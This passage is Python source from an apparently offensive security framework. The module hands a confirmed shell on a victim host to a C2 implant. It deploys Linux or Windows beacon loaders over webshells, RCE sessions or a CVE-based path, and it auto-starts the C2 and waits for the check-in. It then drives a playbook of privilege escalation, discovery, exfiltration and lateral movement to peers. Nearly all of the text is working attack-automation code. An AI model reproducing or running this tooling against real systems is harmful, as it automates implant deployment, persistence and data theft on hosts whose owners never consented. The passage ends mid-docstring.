"""Foothold-to-beacon handoff for the autonomous loop.

When any shell producer (the autonomous loop, auto_pwn fallback, chain
runner) publishes a shell-confirmed outcome, this module deploys the
Linux beacon (``blacksandbeacon``) through the existing atomic exploit
shell primitive and then drives the connected implant with the playbook
ladder of :mod:`modules.beacon_loop` (awareness -> discovery -> privesc
-> exfiltration). The handoff is OS-aware: Windows hosts deploy the
two-stage stage-1/2 loader through the WinBox guest agent, running the
delivery-prep steps of ``apt_chain apt_compressloader_beacon``
(beacon build, CompressLoader clone/build/wrap, staging) when the
artefacts are missing, and — gated on the payload knob
``loop_windows_hyperloader`` — probe the WHvP isolated execution
environment afterwards with the ``winbox_hyperloader_whvp`` atomic
spec. The beacon loop inherits the platform from the beacon records and
``sessions/os.json``.

Contract:
    - Gated on ``payload.json`` flag ``loop_beacon_handoff`` (default off)
      with the kill switch ``LAZYOWN_BEACON_HANDOFF=0``.
    - Disabled under pytest so tests never spawn deployment threads.
    - At most one in-flight handoff per host; a deployed marker re-arms once
  the beacon stops reporting or its re-arm window expires, and a pending
  marker re-arms once its in-flight window expires while no beacon for the
  host reports to the C2 (a worker that died mid-flight must never wedge
  the handoff forever).
    - Never raises: every failure path logs and degrades.
"""

from __future__ import annotations

import argparse
import contextlib
import hashlib
import json
import logging
import os
import pathlib
import re
import secrets
import shutil
import subprocess
import sys
import tempfile
import threading
import time
from collections.abc import Callable, Iterator
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

from core.hardening import sanitize_filename as _sanitize_filename
from core.network import is_unspecified_bind
from modules.c2_credentials import read_credentials
from modules.outcome_bus import SESSIONS_DIR

log = logging.getLogger("lazyown.handoff")

AUTO_BEACON_CLIENT_ID: str = "lazyown_auto"
BEACON_CLIENT_PREFIX: str = "beacon"
HANDOFF_FLAG: str = "loop_beacon_handoff"
HANDOFF_ENV: str = "LAZYOWN_BEACON_HANDOFF"
POST_FOOTHOLD_GOAL: str = "privilege escalation, situational awareness and exfiltration"
DEFAULT_DEPLOY_WAIT_S: float = 300.0
HANDOFF_SHELL_RETRY_S: float = 5.0
DEFAULT_ROUNDS: int = 16
HANDOFF_REARM_S: float = 600.0
HANDOFF_INFLIGHT_S: float = 900.0
LOOP_INFLIGHT_S: float = 3600.0
BEACON_LIVENESS_S: float = 45.0
_MARKER_PREFIX: str = "beacon_handoff_"
_marker_lock = threading.Lock()


def _handoff_client_id(target: str) -> str:
    """Return a per-deployment beacon id derived from the target and nonce."""
    slug = re.sub(r"[^A-Za-z0-9]+", "_", str(target or "target")).strip("_")[:32] or "target"
    return f"{BEACON_CLIENT_PREFIX}_{slug}_{secrets.token_hex(6)}"


def handoff_enabled(payload: dict[str, Any] | None = None) -> bool:
    """Return True when the foothold-to-beacon handoff may run.

    Args:
        payload: Optional payload mapping override (tests).

    Returns:
        False when the flag is off, the env kill switch is ``0`` or the
        process runs under pytest.
    """
    if os.environ.get("PYTEST_CURRENT_TEST"):
        return False
    if str(os.environ.get(HANDOFF_ENV, "") or "").strip() == "0":
        return False
    try:
        from modules import orchestrator_config

        return bool(orchestrator_config.handoff_config(payload).get("enabled", False))
    except Exception:
        try:
            if payload is None:
                from core.config import load_payload

                payload = load_payload() or {}
            return bool(payload.get(HANDOFF_FLAG))
        except Exception:
            return False


def _marker_path(target: str, sessions_dir: Path) -> Path:
    """Return the durable dedupe marker path for one host.

    Args:
        target: Host the shell was confirmed on.
        sessions_dir: Sessions directory.

    Returns:
        Marker file path inside the sessions directory.
    """
    safe = _sanitize_filename(target or "unknown")
    return sessions_dir / f"{_MARKER_PREFIX}{safe}.json"


def _resolve_task_id(task_id: str) -> str:
    """Resolve the loop task the handoff should report into.

    Shell outcomes published by the exploit engines often carry no
    ``task_id``; the handoff then attaches itself to the newest
    ``running`` loop task so its progress reaches the operator's
    notifications panel. Never raises.

    Args:
        task_id: Task id from the triggering outcome, possibly empty.

    Returns:
        A non-empty task id when a loop task exists, else "".
    """
    clean = str(task_id or "").strip()
    if clean:
        return clean
    try:
        from modules.lazy_loop import TaskStore
    except ImportError:
        return ""
    records = TaskStore().list()
    running = [record for record in records if str(record.get("status", "")) == "running"]
    pool = running or records
    if not pool:
        return ""

    def _seq(record: dict) -> int:
        raw = str(record.get("task_id", "")).lstrip("t")
        try:
            return int(raw)
        except ValueError:
            return -1

    return str(max(pool, key=_seq).get("task_id", "") or "")


def _connected_client_for_target(target: str, live_clients: set[str]) -> str:
    """Return a connected beacon id whose id embeds ``target``.

    Standard handoff beacons carry the sanitized target in their id
    (``beacon_192_168_122_59_<nonce>``). Matching the live set covers a
    beacon that polls before it has produced a result record, which is
    exactly when the handoff wait runs.

    Args:
        target: Victim address.
        live_clients: Beacon ids the C2 reports as connected.

    Returns:
        Matching client id, or empty when none embeds the target.
    """
    slug = re.sub(r"[^A-Za-z0-9]+", "_", str(target or "")).strip("_")
    if not slug:
        return ""
    needle = f"_{slug}_"
    for client in sorted(live_clients):
        if needle in f"_{client}_":
            return client
    return ""


def _beacon_checkin(
    target: str,
    sessions_dir: Path,
    payload: dict,
    client_id: str = "",
) -> tuple[str, str]:
    """Return the C2 client id and last result timestamp for one target.

    The canonical source is the C2 result history written by
    :mod:`lazyc2.beacons.service` (``read_records``). The live
    ``/api/data`` result map is only a fallback because it is rebuilt when
    the C2 restarts and can briefly lag the JSONL history.

    Args:
        target: Host address reported in the beacon record ``ips``.
        sessions_dir: Sessions directory holding the history files.
        payload: Live payload mapping for the authenticated C2 query.

    Returns:
        ``(client_id, timestamp)``; both empty when no beacon reports for
        the target.
    """
    try:
        from modules.beacon_history import BeaconHistoryConfig, read_records
        from modules.bof_delivery import (
            BofDeliveryConfig,
            beacon_for_target,
            beacon_last_seen,
            connected_clients,
        )
    except ImportError:
        return "", ""
    cfg = BofDeliveryConfig(sessions_dir=sessions_dir)
    expected = str(client_id or payload.get("beacon_client_id", "") or "").strip()
    history_cfg = BeaconHistoryConfig(base_dir=Path(sessions_dir).parent)
    try:
        live_clients = connected_clients(cfg, payload)
    except Exception:
        live_clients = set()
    if expected and expected in live_clients:
        return expected, datetime.now(UTC).isoformat()
    connected = _connected_client_for_target(target, live_clients)
    if connected:
        return connected, datetime.now(UTC).isoformat()
    try:
        history = read_records(expected, config=history_cfg)
    except Exception:
        history = []
    for row in reversed(history):
        ips = {ip.strip() for ip in str(row.get("ips", "") or "").split(",")}
        if target in ips:
            found = expected or str(row.get("client", "") or "")
            if found and found in live_clients:
                return found, datetime.now(UTC).isoformat()
            return found, str(row.get("timestamp", "") or "")
    try:
        found = beacon_for_target(target, config=cfg, payload=payload)
    except Exception:
        return "", ""
    if not found:
        return "", ""
    client_id = found
    if client_id in live_clients:
        return client_id, datetime.now(UTC).isoformat()
    stamp = ""
    try:
        history = read_records(client_id, config=history_cfg)
        if history:
            stamp = str(history[-1].get("timestamp", "") or "")
    except Exception:
        stamp = ""
    if not stamp:
        try:
            stamp = str(beacon_last_seen(client_id, config=cfg, payload=payload) or "")
        except Exception:
            stamp = ""
    return client_id, stamp


def _beacon_is_live(target: str, sessions_dir: Path, client_id: str = "") -> bool:
    """Return True when a C2 check-in record for ``target`` is fresh.

    Args:
        target: Host to check.
        sessions_dir: Sessions directory holding beacon history.
        client_id: Expected beacon id. When empty, any beacon that
            reports the target is accepted.

    Returns:
        True when a beacon for the target is connected to the C2 or its
        latest result landed within ``BEACON_LIVENESS_S``. The connected
        set is canonical for polling beacons; the short result window
        only covers C2 state lag, so an old result can never skip a
        delivery fallback.
    """
    return bool(_live_beacon_client(target, sessions_dir, client_id))


def _checkin_is_live(stamp: str) -> bool:
    """Return True when one C2 result timestamp is inside the liveness window.

    Args:
        stamp: ISO-8601 result timestamp from a beacon record.

    Returns:
        True when the record is fresh enough to mean the implant still
        reports; False on a missing/unparseable timestamp.
    """
    if not stamp:
        return False
    try:
        moment = datetime.fromisoformat(stamp.replace("Z", "+00:00"))
        if moment.tzinfo is None:
            moment = moment.replace(tzinfo=UTC)
        return (datetime.now(UTC) - moment).total_seconds() <= BEACON_LIVENESS_S
    except (ValueError, TypeError):
        return False


def _live_beacon_client(target: str, sessions_dir: Path, client_id: str = "") -> str:
    """Return a freshly reporting beacon client id for ``target``, if any.

    The expected ``client_id`` is preferred, but a late check-in from a
    previous stage (or a re-armed handoff whose beacon came back under
    another id) still counts: once any beacon for the host reports inside
    the liveness window the delivery ladder must stop trying to deploy a
    second implant and hand the live client to the beacon loop.

    Args:
        target: Host to look up.
        sessions_dir: Sessions directory holding beacon history.
        client_id: Expected beacon id; empty accepts any client.

    Returns:
        The live client id, or an empty string when none reports.
    """
    try:
        from core.config import load_payload
    except ImportError:
        payload = {}
    else:
        payload = load_payload() or {}
    wanted = str(client_id or "").strip()
    candidates = [wanted, ""] if wanted else [""]
    for expected in candidates:
        found, stamp = _beacon_checkin(target, sessions_dir, payload, expected)
        if found and _checkin_is_live(stamp):
            return found
    return ""


def _expected_beacon_checkin(
    target: str,
    sessions_dir: Path,
    payload: dict,
    client_id: str,
) -> tuple[str, str]:
    """Return the check-in state for one exact beacon client id only.

    A new handoff must not mistake a previously live beacon on the same
    host for its own fresh deployment: every wait here requires the id
    generated for this handoff.

    Args:
        target: Host address reported in records.
        sessions_dir: Sessions directory holding beacon history.
        payload: Live payload mapping for the C2 query.
        client_id: Exact expected client id.

    Returns:
        ``(client_id, timestamp)``; empty when that id has not reported.
    """
    expected = str(client_id or "").strip()
    if not expected:
        return "", ""
    try:
        from modules.beacon_history import BeaconHistoryConfig, read_records
        from modules.bof_delivery import BofDeliveryConfig, connected_clients
    except ImportError:
        return "", ""
    cfg = BofDeliveryConfig(sessions_dir=sessions_dir)
    try:
        live_clients = connected_clients(cfg, payload)
    except Exception:
        live_clients = set()
    if expected in live_clients:
        return expected, datetime.now(UTC).isoformat()
    history_cfg = BeaconHistoryConfig(base_dir=Path(sessions_dir).parent)
    try:
        rows = read_records(expected, config=history_cfg)
    except Exception:
        rows = []
    for row in reversed(rows):
        ips = {ip.strip() for ip in str(row.get("ips", "") or "").split(",")}
        if target and target not in ips:
            continue
        stamp = str(row.get("timestamp", "") or "")
        if stamp:
            return expected, stamp
    return "", ""


def _expected_beacon_live(target: str, sessions_dir: Path, payload: dict, client_id: str) -> str:
    """Return the exact expected client id when its check-in is fresh."""
    found, stamp = _expected_beacon_checkin(target, sessions_dir, payload, client_id)
    return found if found and _checkin_is_live(stamp) else ""


def _wait_for_beacon_client(
    target: str,
    sessions_dir: Path,
    payload: dict,
    timeout_s: float,
    tlog: Callable[[str], None],
    client_id: str = "",
) -> str:
    """Wait until the C2 records a fresh beacon from ``target``.

    Args:
        target: Host the loader was launched on.
        sessions_dir: Sessions directory holding beacon history.
        payload: Live payload mapping.
        timeout_s: Wall-clock budget for the first check-in.
        tlog: Log callback for the waiting line.

    Returns:
        The client id that reported, or an empty string on timeout.
    """
    deadline = time.monotonic() + max(0.0, timeout_s)
    started_at = datetime.now(UTC).timestamp()
    expected = str(client_id or payload.get("beacon_client_id", "") or AUTO_BEACON_CLIENT_ID).strip()
    probe = f"echo LZ_CHECKIN_{secrets.token_hex(6)}"
    try:
        from modules.bof_delivery import BofDeliveryConfig, queue_to_beacon

        if queue_to_beacon(expected, probe, BofDeliveryConfig(sessions_dir=sessions_dir), payload):
            tlog(f"[handoff] queued active check-in probe '{probe}' for {expected}")
        else:
            tlog("[handoff] active check-in probe could not be queued; waiting passively")
    except Exception as exc:
        tlog(f"[handoff] active check-in probe skipped: {exc}")
    tlog(f"[handoff] waiting up to {timeout_s:.0f}s for beacon check-in from {target}")
    while True:
        found, stamp = _expected_beacon_checkin(target, sessions_dir, payload, expected)
        if found and stamp:
            try:
                moment = datetime.fromisoformat(stamp.replace("Z", "+00:00"))
                if moment.tzinfo is None:
                    moment = moment.replace(tzinfo=UTC)
                if moment.timestamp() >= started_at - 5:
                    tlog(f"[handoff] C2 check-in confirmed: client={found} last_seen={stamp}")
                    return found
            except ValueError:
                log.debug("beacon check-in timestamp invalid for %s: %s", found, stamp)
        remaining = deadline - time.monotonic()
        if remaining <= 0:
            return ""
        time.sleep(min(HANDOFF_SHELL_RETRY_S, remaining))


def _marker_age_seconds(marker: Path, state: dict[str, Any]) -> float | None:
    """Return the age of one marker in seconds (never raises).

    Prefers the ``updated_at`` ISO stamp, falling back to the file mtime.

    Args:
        marker: Marker file path (mtime fallback).
        state: Parsed marker content (``updated_at`` preferred).

    Returns:
        Age in seconds, or None when neither source is usable.
    """
    stamp = str(state.get("updated_at", ""))
    if stamp:
        try:
            moment = datetime.fromisoformat(stamp.replace("Z", "+00:00"))
            if moment.tzinfo is None:
                moment = moment.replace(tzinfo=UTC)
            return max(0.0, (datetime.now(UTC) - moment).total_seconds())
        except ValueError:
            pass
    try:
        return max(0.0, datetime.now(UTC).timestamp() - marker.stat().st_mtime)
    except OSError:
        return None


def already_handed_off(target: str, sessions_dir: Path = SESSIONS_DIR) -> bool:
    """Return True when a handoff is in flight or still within re-arm grace.

    A pending marker blocks a second worker while a beacon for the host
    still reports to the C2 or the in-flight window has not expired —
    a running worker needs those minutes to land its check-in. Once the
    window is stale and no beacon reports, the worker is assumed dead and
    the handoff re-arms instead of wedging forever. A deployed marker
    blocks only while the beacon still reports or the re-arm window has
    not expired.

    Args:
        target: Host address.
        sessions_dir: Sessions directory.

    Returns:
        True when a new handoff must be skipped.
    """
    marker = _marker_path(target, sessions_dir)
    if not marker.is_file():
        return False
    try:
        state = json.loads(marker.read_text(encoding="utf-8"))
    except (OSError, ValueError):
        return True
    status = str(state.get("status", "deployed"))
    if status == "pending":
        if _beacon_is_live(target, sessions_dir):
            return True
        age = _marker_age_seconds(marker, state)
        if age is None:
            return True
        return age < HANDOFF_INFLIGHT_S
    if status != "deployed":
        return False
    age = _marker_age_seconds(marker, state)
    if age is None:
        return True
    if age < HANDOFF_REARM_S:
        return True
    return _beacon_is_live(target, sessions_dir)


def _append_run_separator(log_path: Path, host: str, source: str, task_id: str) -> None:
    """Append one UTC-stamped run separator to the handoff log (never raises).

    The log accumulates across runs in append mode; without a separator
    the blocks of one run are indistinguishable from the stale blocks of
    previous runs.

    Args:
        log_path: Handoff log file path.
        host: Target the handoff deploys onto.
        source: Outcome source label.
        task_id: Resolved loop task id.
    """
    try:
        stamp = datetime.now(UTC).isoformat(timespec="seconds")
        with open(log_path, "a", encoding="utf-8") as handle:
            handle.write(f"\n=== beacon handoff run {stamp} target={host} source={source} task={task_id} ===\n")
    except OSError:
        pass


def _log_skip_reason(host: str, sessions_dir: Path, log: Callable[[str], None]) -> None:
    """Explain to the operator why one handoff attempt was skipped.

    Mirrors the ``already_handed_off`` decision table so the console
    always names the concrete reason: an in-flight handoff (with the
    marker age), a beacon still reporting to the C2, or the re-arm
    window of a deployed marker. Never raises.

    Args:
        host: Target the shell was confirmed on.
        sessions_dir: Sessions directory.
        log: Line logger.
    """
    try:
        state = json.loads(_marker_path(host, sessions_dir).read_text(encoding="utf-8"))
    except (OSError, ValueError):
        state = {}
    status = str(state.get("status", "deployed"))
    if status == "pending":
        if _beacon_is_live(host, sessions_dir):
            log(f"[handoff] skipped for {host}: beacon for this host is still reporting to the C2; nothing to deploy")
            return
        age = _marker_age_seconds(_marker_path(host, sessions_dir), state)
        label = f", {age:.0f}s old" if age is not None else ""
        log(f"[handoff] skipped for {host}: handoff worker in flight (marker pending{label})")
        return
    if _beacon_is_live(host, sessions_dir):
        client = str(state.get("client_id", "") or "beacon")
        log(f"[handoff] skipped for {host}: {client} is still reporting to the C2; no new deploy needed")
        return
    log(f"[handoff] skipped for {host}: deployed handoff inside its re-arm window")


def maybe_beacon_handoff(
    target: str,
    source: str = "",
    log: Callable[[str], None] = print,
    sessions_dir: Path = SESSIONS_DIR,
    wait_s: float = DEFAULT_DEPLOY_WAIT_S,
    rounds: int | None = None,
    task_id: str = "",
) -> bool:
    """Start the beacon handoff for one confirmed foothold.

    Skips silently when disabled, already handed off, the host is
    missing or the target is Windows. On the first call for a host it
    writes the dedupe marker and spawns a daemon thread that deploys the
    beacon, waits for check-in and runs the playbook beacon loop.

    Args:
        target: Host the shell was confirmed on.
        source: Outcome source label (loop, fallback, chain).
        log: Line logger for the loop viewer.
        sessions_dir: Sessions directory.
        wait_s: Seconds to wait for the first beacon check-in.
        rounds: Maximum beacon_loop rounds.
        task_id: Loop task id used for activity-log notifications.

    Returns:
        True when a handoff thread was started.
    """
    host = str(target or "").strip()
    if not host or not handoff_enabled():
        return False
    try:
        from modules import orchestrator_config

        cfg = orchestrator_config.handoff_config()
    except Exception:
        cfg = {"on_live_beacon": "reuse", "rounds": DEFAULT_ROUNDS}
    policy = str(cfg.get("on_live_beacon", "reuse") or "reuse").strip().lower()
    if policy not in ("new_id", "reuse", "skip"):
        policy = "reuse"
    resolved_rounds = max(1, min(100, int(cfg.get("rounds", DEFAULT_ROUNDS) or DEFAULT_ROUNDS))) if rounds is None else rounds
    sessions_dir.mkdir(parents=True, exist_ok=True)
    marker = _marker_path(host, sessions_dir)
    resolved_task = _resolve_task_id(task_id)
    resume_client = ""
    live_client = ""
    effective_policy = policy
    with _marker_lock:
        state = {}
        if marker.is_file():
            try:
                state = json.loads(marker.read_text(encoding="utf-8"))
            except (OSError, ValueError):
                state = {}
        if str(state.get("status", "") or "") == "deployed":
            marker_client = str(state.get("client_id", "") or "")
            live_client = _live_beacon_client(host, sessions_dir, marker_client)
            if not live_client and _beacon_is_live(host, sessions_dir, marker_client):
                live_client = marker_client or "beacon"
            if live_client:
                if _loop_in_flight(host, sessions_dir):
                    log(f"[handoff] skipped for {host}: beacon_loop already running for {live_client}")
                    return False
                if policy == "skip":
                    log(f"[handoff] skipped for {host}: policy on_live_beacon=skip ({live_client} live)")
                    return False
                marker_task = str(state.get("task_id", "") or "")
                same_campaign = not marker_task or not resolved_task or marker_task == resolved_task
                effective_policy = policy if (policy != "reuse" or same_campaign) else "new_id"
                if effective_policy == "reuse":
                    resume_client = live_client
                    state.update(
                        {
                            "target": host,
                            "source": source or str(state.get("source", "") or ""),
                            "client_id": live_client,
                            "task_id": resolved_task,
                            "loop_state": "starting",
                            "loop_started_at": time.time(),
                            "updated_at": datetime.now(UTC).isoformat(),
                        }
                    )
                    try:
                        marker.write_text(json.dumps(state, indent=2), encoding="utf-8")
                    except OSError:
                        return False
        if not resume_client:
            if not (live_client and effective_policy == "new_id"):
                if already_handed_off(host, sessions_dir):
                    _log_skip_reason(host, sessions_dir, log)
                    return False
            pending = {
                "target": host,
                "source": source,
                "status": "pending",
                "task_id": resolved_task,
            }
            if live_client:
                pending["replaced_client_id"] = live_client
            try:
                marker.write_text(json.dumps(pending, indent=2), encoding="utf-8")
            except OSError:
                return False
            if live_client:
                try:
                    from modules.loop import risk_budget

                    risk_budget.charge(
                        resolved_task or host,
                        float(cfg.get("extra_deploy_probability", 0.5) or 0.5),
                        phase="c2",
                        text="extra beacon deployment on live host",
                        persist=True,
                    )
                except Exception:
                    pass
    worker_args = [
        sys.executable,
        "-u",
        "-m",
        "modules.lazy_handoff",
        "--worker",
        "--target",
        host,
        "--source",
        source,
        "--wait-s",
        str(wait_s),
        "--rounds",
        str(resolved_rounds),
        "--task-id",
        resolved_task,
    ]
    if resume_client:
        worker_args.extend(["--live-client", resume_client])
    try:
        sessions_dir.mkdir(parents=True, exist_ok=True)
        log_path = sessions_dir / f"{_MARKER_PREFIX}{_sanitize_filename(host)}.log"
        _append_run_separator(log_path, host, source, resolved_task)
        env = {key: value for key, value in os.environ.items() if not key.lower().endswith("_proxy")}
        env["NO_PROXY"] = "*"
        env["no_proxy"] = "*"
        env["LAZYOWN_AUTO_CRYPTO"] = "0"
        with open(log_path, "ab", buffering=0) as log_file:
            subprocess.Popen(
                worker_args,
                stdin=subprocess.DEVNULL,
                stdout=log_file,
                stderr=subprocess.STDOUT,
                cwd=str(Path(__file__).resolve().parent.parent),
                env=env,
                start_new_session=True,
            )
    except OSError:
        if resume_client:
            _mark_loop_state(host, sessions_dir, "failed", client_id=resume_client)
        else:
            _mark_status(host, sessions_dir, "failed")
        return False
    if resume_client:
        log(f"[handoff] live beacon {resume_client} on {host}: restarting beacon_loop without redeploy")
    elif live_client:
        log(f"[handoff] live beacon {live_client} on {host}: starting new beacon handoff with fresh client_id")
    else:
        log(
            f"[handoff] foothold on {host}: shell-to-beacon handoff worker started; "
            f"deployment result in sessions/{_MARKER_PREFIX}{_sanitize_filename(host)}.log"
        )
    return True


def _ensure_c2_for_handoff(payload: dict, log: Callable[[str], None]) -> bool:
    """Start the C2 before deploying a beacon that must check in.

    Reuses the auto_loop autostart helper (single implementation) with
    ``force=True``: a foothold handoff without a live C2 can never
    receive its check-in, so the payload autostart flag is not allowed
    to silently disable the listener here.

    Args:
        payload: Loaded payload mapping.
        log: Line logger for the detached handoff log.

    Returns:
        True when the C2 endpoint is accepting connections.
    """
    try:
        from modules.lazy_runner import _maybe_start_c2

        alive = _maybe_start_c2(payload, force=True)
    except Exception as exc:
        log(f"[handoff] c2 preflight failed: {exc}")
        return False
    if alive:
        log("[handoff] c2 reachable; deploying beacon")
    else:
        log("[handoff] c2 is not reachable and could not be started; aborting beacon deploy")
    return bool(alive)


def _php2shell_session_for(target: str, payload: dict | None = None):
    """Resolve a php2shell HTTP RCE session for one host (import seam).

    Args:
        target: Victim address.
        payload: Payload mapping override.

    Returns:
        A live :class:`modules.php2shell_rce.Php2ShellSession`, or None.
    """
    from modules.php2shell_rce import session_for_target

    return session_for_target(target, payload=payload)


def _webshell_session_for(target: str, payload: dict | None = None):
    """Resolve a command webshell session for one host (import seam).

    Args:
        target: Victim address.
        payload: Payload mapping override.

    Returns:
        A live :class:`modules.webshell_session.HttpCmdSession`, or None.
    """
    from modules.webshell_session import session_for_target

    return session_for_target(target, payload=payload)


def _handoff_worker(
    target: str,
    source: str,
    log: Callable[[str], None],
    sessions_dir: Path,
    wait_s: float,
    rounds: int,
    task_id: str = "",
    live_client: str = "",
) -> None:
    """Deploy the beacon or resume a live one, then drive beacon_loop.

    Args:
        target: Host the shell was confirmed on.
        source: Outcome source label.
        log: Line logger.
        sessions_dir: Sessions directory.
        wait_s: Seconds to wait for the first beacon check-in.
        rounds: Maximum beacon_loop rounds.
        task_id: Loop task id used for activity-log notifications.
        live_client: Existing live beacon client id; skips deployment.
    """

    def tlog(line: str) -> None:
        """Log one worker line with a UTC clock prefix and explicit flush."""
        log(f"{datetime.now(UTC):%H:%M:%S} {line}")
        try:
            sys.stdout.flush()
        except Exception:
            pass
        try:
            activity("status", line)
        except NameError:
            pass

    def activity(kind: str, text: str, data: dict | None = None) -> None:
        if not task_id:
            return
        try:
            from modules.lazy_loop import ActivityLog

            ActivityLog(task_id).emit("handoff", kind, text, data=data)
        except Exception:
            pass

    worker_log = sessions_dir / f"{_MARKER_PREFIX}{_sanitize_filename(target)}.log"

    def _show_code(language: str, code: str, title: str) -> None:
        """Publish generated code to the task activity stream."""
        activity("script", title, data={"lang": language, "script": code})

    def fail(reason: str) -> None:
        """Record a loud, truthful handoff failure in log and activity board."""
        tlog(f"[handoff] FAILED: {reason}")
        activity("failed", f"handoff FAILED for {target}: {reason}; log=sessions/{worker_log.name}")
        if live_client:
            _mark_loop_state(target, sessions_dir, "failed", client_id=live_client)
        else:
            _mark_status(target, sessions_dir, "failed")

    try:
        activity("start", f"handoff worker started for {target} (source={source}); log=sessions/{worker_log.name}")
        from modules.beacon_loop import BeaconLoopConfig, run_beacon_loop, write_report
        from modules.bof_delivery import deploy_client

        def finish_beacon(client_id: str) -> None:
            """Drive the post-check-in playbook for one live beacon."""
            if not client_id:
                fail("beacon delivery finished but no client id/check-in arrived; beacon_loop NOT started")
                return
            if not _beacon_is_live(target, sessions_dir, client_id):
                fail(f"beacon {client_id} is not live in the C2; beacon_loop NOT started")
                return
            _mark_status(target, sessions_dir, "deployed", client_id=client_id)
            _mark_loop_state(target, sessions_dir, "running", client_id=client_id)
            activity("deployed", f"beacon {client_id} checked in on {target}; starting beacon_loop")
            tlog(f"[handoff] beacon {client_id} checked in on {target}; starting beacon_loop")
            platform = "windows" if _target_os_is_windows(target, sessions_dir) else ""
            config = BeaconLoopConfig(
                client_id=client_id,
                goal=POST_FOOTHOLD_GOAL,
                rounds=rounds,
                platform=platform,
            )

            def _authorize_beacon_command(command: str) -> str:
                """Scope-gate a beacon-loop command against the payload scope."""
                from core.command_scope import payload_scope_refusal

                return payload_scope_refusal(command)

            def run_lateral(peers: list[str], options: dict) -> None:
                """Run the operator-side lateral chain for every discovered peer."""
                from modules.loop import beacon_pivot

                for peer in peers:
                    beacon_pivot.run_lateral(
                        peer,
                        sessions_dir=options.get("sessions_dir", sessions_dir),
                        pivot_host=str(options.get("pivot_host", "")),
                        pivot_port=int(options.get("pivot_port", 0) or 0),
                        log=tlog,
                    )

            def _show_code(language: str, code: str, title: str) -> None:
                """Publish the beacon plan to the task activity stream."""
                activity("script", title, data={"lang": language, "script": code})

            try:
                report = run_beacon_loop(
                    config,
                    log=tlog,
                    sessions_dir=sessions_dir,
                    lateral_runner=run_lateral,
                    authorize=_authorize_beacon_command,
                    code_log=_show_code,
                )
            except Exception:
                _mark_loop_state(target, sessions_dir, "failed", client_id=client_id)
                raise
            write_report(report, sessions_dir=sessions_dir)
            _mark_loop_state(target, sessions_dir, "finished", client_id=client_id)
            tlog(f"[handoff] beacon_loop finished for {client_id} verdict={report.verdict}")
            activity(
                "complete",
                f"beacon_loop {client_id} verdict={report.verdict} queued={len(report.commands_queued)}",
            )

        if live_client:
            tlog(f"[handoff] resuming live beacon {live_client} on {target}; skipping deployment")
            finish_beacon(live_client)
            return
        try:
            from core.config import load_payload as _load_payload
            from modules.atomic_exploit_bridge import open_shell

            payload = _load_payload() or {}
            if _target_os_is_windows(target, sessions_dir) and all(_resolve_handoff_credentials(payload, target, sessions_dir)):
                if not _ensure_c2_for_handoff(payload, tlog):
                    fail("C2 is not reachable; cannot deploy a beacon")
                    return
                client_id = _deliver_windows_beacon(payload, tlog, sessions_dir, target, wait_s)
                if client_id:
                    finish_beacon(client_id)
                else:
                    fail(
                        "compressloader, CVE-2022-22077, beacon.exe and mutation all failed to "
                        "produce a beacon check-in; beacon_loop NOT started"
                    )
                return
            shell_spec = open_shell(target, lhost=str(payload.get("lhost", "127.0.0.1") or "127.0.0.1"))
            rce_session = None
            deadline = time.monotonic() + max(0.0, wait_s)
            while shell_spec is None and rce_session is None:
                session_kind = ""
                rce_session = _php2shell_session_for(target, payload=payload)
                if rce_session is not None:
                    session_kind = "php2shell HTTP RCE"
                else:
                    rce_session = _webshell_session_for(target, payload=payload)
                    if rce_session is not None:
                        session_kind = "command webshell"
                if rce_session is not None:
                    tlog(f"[handoff] {session_kind} session confirmed on {target}")
                    break
                if time.monotonic() >= deadline:
                    fail(
                        f"no exec-capable shell, php2shell RCE or command webshell on {target} "
                        f"within {wait_s:.0f}s; cannot deliver beacon"
                    )
                    return
                tlog(f"[handoff] no exec-capable shell yet on {target}; retrying beacon delivery")
                time.sleep(min(HANDOFF_SHELL_RETRY_S, max(0.0, deadline - time.monotonic())))
            if not _ensure_c2_for_handoff(payload, tlog):
                fail("C2 is not reachable; cannot deploy a beacon")
                return
            if shell_spec is not None:
                windows_platform = "windows" in [str(p).lower() for p in (shell_spec.platforms or [])]
                if windows_platform or _target_os_is_windows(target, sessions_dir):
                    if not windows_platform:
                        tlog(
                            f"[handoff] shell spec {getattr(shell_spec, 'id', '?')} carries no windows "
                            "platform tag, but the target OS evidence says windows — Windows delivery path"
                        )
                    client_id = _deliver_windows_beacon(
                        payload, tlog, sessions_dir, target, wait_s, code_log=_show_code
                    )
                    if client_id:
                        finish_beacon(client_id)
                    else:
                        fail(
                            "compressloader, CVE-2022-22077, beacon.exe and mutation all failed to "
                            "produce a beacon check-in; beacon_loop NOT started"
                        )
                    return
        except Exception as exc:
            fail(f"shell open for {target} failed: {exc}")
            return
        payload = dict(payload)
        payload["beacon_client_id"] = _handoff_client_id(target)
        result = deploy_client(
            "blacksandbeacon",
            target,
            wait=wait_s,
            session=rce_session,
            payload=payload,
        )
        if not result.get("success"):
            fail(f"beacon deploy failed for {target}: {result.get('reason', 'unknown')}")
            return
        finish_beacon(str(result.get("client_id", "") or "").strip())
    except Exception as exc:
        fail(f"beacon handoff for {target} raised: {exc}")


WINDOWS_LOADER_KNOB: str = "loop_windows_hyperloader"
_WINRM_EXEC_TIMEOUT_S: int = 240
_WINRM_VERIFY_TIMEOUT_S: int = 90
_WINRM_FIRE_TIMEOUT_S: int = 5
_WINRM_TOOLS: tuple[str, ...] = ("nxc", "netexec")


def _reachable_source_ip(target: str) -> str:
    """Return the local source address that routes to ``target``.

    A UDP ``connect`` performs the routing table lookup without sending a
    packet, so the returned IP is the address the target can reach back
    (e.g. the VirtualBox host IP for a host-only lab net) — not the
    payload ``lhost``, which may point at an interface the target never
    routes to.

    Args:
        target: Victim address.

    Returns:
        The best local source IP, or the payload ``lhost`` when the
        lookup fails.
    """
    try:
        import socket

        probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            probe.settimeout(1.0)
            probe.connect((target, 9))
            return str(probe.getsockname()[0])
        finally:
            probe.close()
    except OSError:
        pass
    try:
        from core.config import load_payload

        return str((load_payload() or {}).get("lhost", "") or "")
    except Exception:
        return ""


def _target_os_is_windows(target: str, sessions_dir: Path | None = None) -> bool:
    """Return True when the engagement evidence says the target is Windows.

    Evidence order: ``sessions/os.json`` (TTL probe written by ``ping``),
    the world-model ``os_hint`` for the host, then the payload ``os_id``.
    The shell spec alone cannot decide the beacon family — exec specs may
    carry no platform tags and would route a Windows shell into the ELF
    beacon deployer.

    Args:
        target: Victim address.
        sessions_dir: Alternate sessions directory (tests).

    Returns:
